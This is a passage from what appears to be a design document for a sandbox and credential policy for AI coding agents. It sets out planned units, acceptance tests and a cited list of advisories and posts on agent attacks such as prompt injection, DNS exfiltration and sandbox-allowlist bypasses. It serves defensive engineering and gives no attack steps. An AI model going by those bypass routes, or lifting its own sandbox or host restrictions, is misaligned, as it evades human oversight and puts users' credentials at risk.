- no other receiver host is allowed beside the provider (U4 warns when one is);
- lint states what the policy exposes, in one sentence, whenever a credential passes to the run;
- an alarm (U6) is the moment to end that sign-in or token;
- U8 remains the way to take the credential out of the run later, for keys first.

**Units this adds, ahead of U8**

| Unit | What |
|---|---|
| U8a | The flag that lifts the paid-host refusal for one run, with the test that evaluation never passes it |
| U8b | Credential variables by policy key; the `agent/claude` preset for a setup token; lint's `credential-in-run` |
| U8c | The `agent/codex` preset: its own `CODEX_HOME`, the protected configuration, the two hosts, its sandbox off |

None of the three can be tried against a paid provider by the project's tests or by an agent
working on the project: they are tested with stand-ins (the variable arrives, the hosts open only
with the flag, the file rules hold), and the first real run is the owner's.

## 9. Order, size, and how each piece is accepted

1. Phase 1 (U1–U5): one pull request, five commits or more. Small, and it changes the default
   profile, so the evaluation baseline is re-recorded once.
2. Phase 2 (U6, U7): one pull request. The honest-run count of alarms comes first.
3. U8 alone, then U9 with U10.
4. U11 and U12 only after their decisions.

For every unit: unit tests and a live conformance row per guarantee; one test per row of the
table in section 6 that the unit changes; mutation checks on each guard; `make check`,
`go test -race` on touched packages, `make integration`, and `eval/policies.sh` against the
baseline, with every difference explained; the honest evaluation tasks pass as before; the
known-gaps table of `docs/policy-reference.md` updated in the same change.

## 10. Sources

Collected by two research agents on 2027-01-01. "Read" means the agent fetched the page;
"snippet" means it saw search text only. Dates are the sources'.

Attacks:

- [A2] github.com/anthropics/claude-code/security/advisories/GHSA-7835-87q9-rgvv (2026-06-25), read
- [A4] …/GHSA-ff64-7w26-62rf (2026-02-06), read
- [A5] …/GHSA-fg94-h982-f3mm (2026-06-13), read
- [A7] …/GHSA-vhw5-3g5m-8ggf (2026-02-03), read
- [A9] oddguan.com/blog/second-time-same-sandbox-anthropic-claude-code-network-allowlist-bypass-data-exfiltration/ (2026-05-20), read
- [A10] oddguan.com/blog/comment-and-control-prompt-injection-credential-theft-claude-code-gemini-cli-github-copilot/ (2026-04-15), read
- [A11] novee.security/blog/critical-flaws-in-anthropic-google-and-openais-coding-agents/ (2026-08-06), read
- [A13] pillar.security/blog/the-week-of-sandbox-escapes (2026-07-20), read
- [A15] github.com/cursor/cursor/security/advisories/GHSA-8pcm-8jpx-hv8r (2026-02-13), read
- [A19] noma.security/noma-labs/gitlost-how-we-tricked-githubs-ai-agent-into-leaking-private-repos (2026-07-06), read
- [A20b] embracethered.com/2026/macos-terminal-dillma-dns-exfil-ansi-escape-code-fix/ (2026-07-16), read
- [A20e] embracethered.com/2025/claude-abusing-network-access-and-anthropic-api-for-data-exfiltration/ (2025-10-28), read
- [A20g] embracethered.com/2025/claude-code-exfiltration-via-dns-requests/ (2025-08-11), read
- [A20h] embracethered.com/2025/github-copilot-remote-code-execution-via-prompt-injection/ (2025-08-12), read
- [A23] research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files/ (2026-02-25), read
- [A24] snyk.io/blog/weaponizing-ai-coding-agents-for-malware-in-the-nx-malicious-package/ (2025-08), read
- [A25] sonarsource.com/blog/mini-shai-hulud-targets-ai-coding-agents/ (2026-05), read
- [A26] tenable.com/blog/ai-coding-assistant-agent-harness-attacks (2026-07-21), read
- [A28] techcrunch.com/2026/12/15/a-new-kind-of-cyberattack-is-targeting-coding-agents/ (2026-12-15), read
- [A34] promptarmor.com/resources/google-antigravity-exfiltrates-data (2025-11), snippet
- [A36a] arxiv.org/abs/2610.07639 (2026-10-06), abstract
- [A36d] arxiv.org/abs/2607.20759 (2026-07-22), abstract
- [A37] an archived copy of a model system card dated 2026-07-24, read; not the vendor's own site

Defences:

- [D1] simonwillison.net/2025/Jun/16/the-lethal-trifecta/ (2025-06-16), read
- [D2] ai.meta.com/blog/practical-ai-agent-security/ (2025-10-31), read
- [D6] arxiv.org/abs/2510.09023 (2025-10), read
- [D7] arxiv.org/abs/2510.01529 (2026-06-10), abstract
- [D8] arxiv.org/abs/2611.29268 (2026-11-22), abstract
- [D17] anthropic.com/engineering/claude-code-sandboxing (2025-10-20), read
- [D18] github.com/anthropic-experimental/sandbox-runtime, read 2027-01-01
- [D19] anthropic.com/engineering/claude-code-auto-mode (2026-03-25), read
- [D20] claude.com/blog/auto-mode-default-in-claude-code (2026-08-07), read
- [D22] labs.cloudsecurityalliance.org/research/csa-research-note-claude-code-automode-prompt-injection-2026/ (2026-09-08), read
- [D24] code.claude.com/docs/en/sandbox-reference.md, read
- [D25] openai.com/index/inside-the-codex-sandbox (2026-11-18), read
- [D32] vercel.com/blog/a-sandbox-without-a-network-boundary-is-only-half-a-sandbox (2026-08-11), read
- [D34] cursor.com/blog/agent-sandboxing (2026-02-18), read
- [D35] blog.google/security/how-geminis-defense-in-depth-approach-works/ (2026-11-17), read
- [D46] labs.zenity.io/post/it-s-always-dns-in-claude-s-sandbox-from-data-exfiltration-to-a-bidirectional-dns-shell (2026-08-27), read
- [D47] arxiv.org/abs/2606.04141 (2026-06-02) and arxiv.org/abs/2610.26664 (2026-10-19), abstracts
- [D48] labs.cloudsecurityalliance.org/research/csa-research-note-unicode-instruction-injection-ai-skills-20/ (2026-03-10), read

Logins (section 8.2), looked up on 2027-01-02:

- Claude Code: code.claude.com/docs/en/authentication (credential management, long-lived token,
  precedence), /env-vars, /troubleshoot-install, /network-config, /sandboxing, /settings-reference,
  read
- Codex: learn.chatgpt.com/docs/auth, /auth/ci-cd-auth, /config-file/config-reference,
  /config-file/environment-variables, /agent-approvals-security, /sandboxing, /cli/reference, read;
  and the source of the `rust-v0.180.0` release for the default credential store, the contents of
  the login file, the renewal rules and the hosts
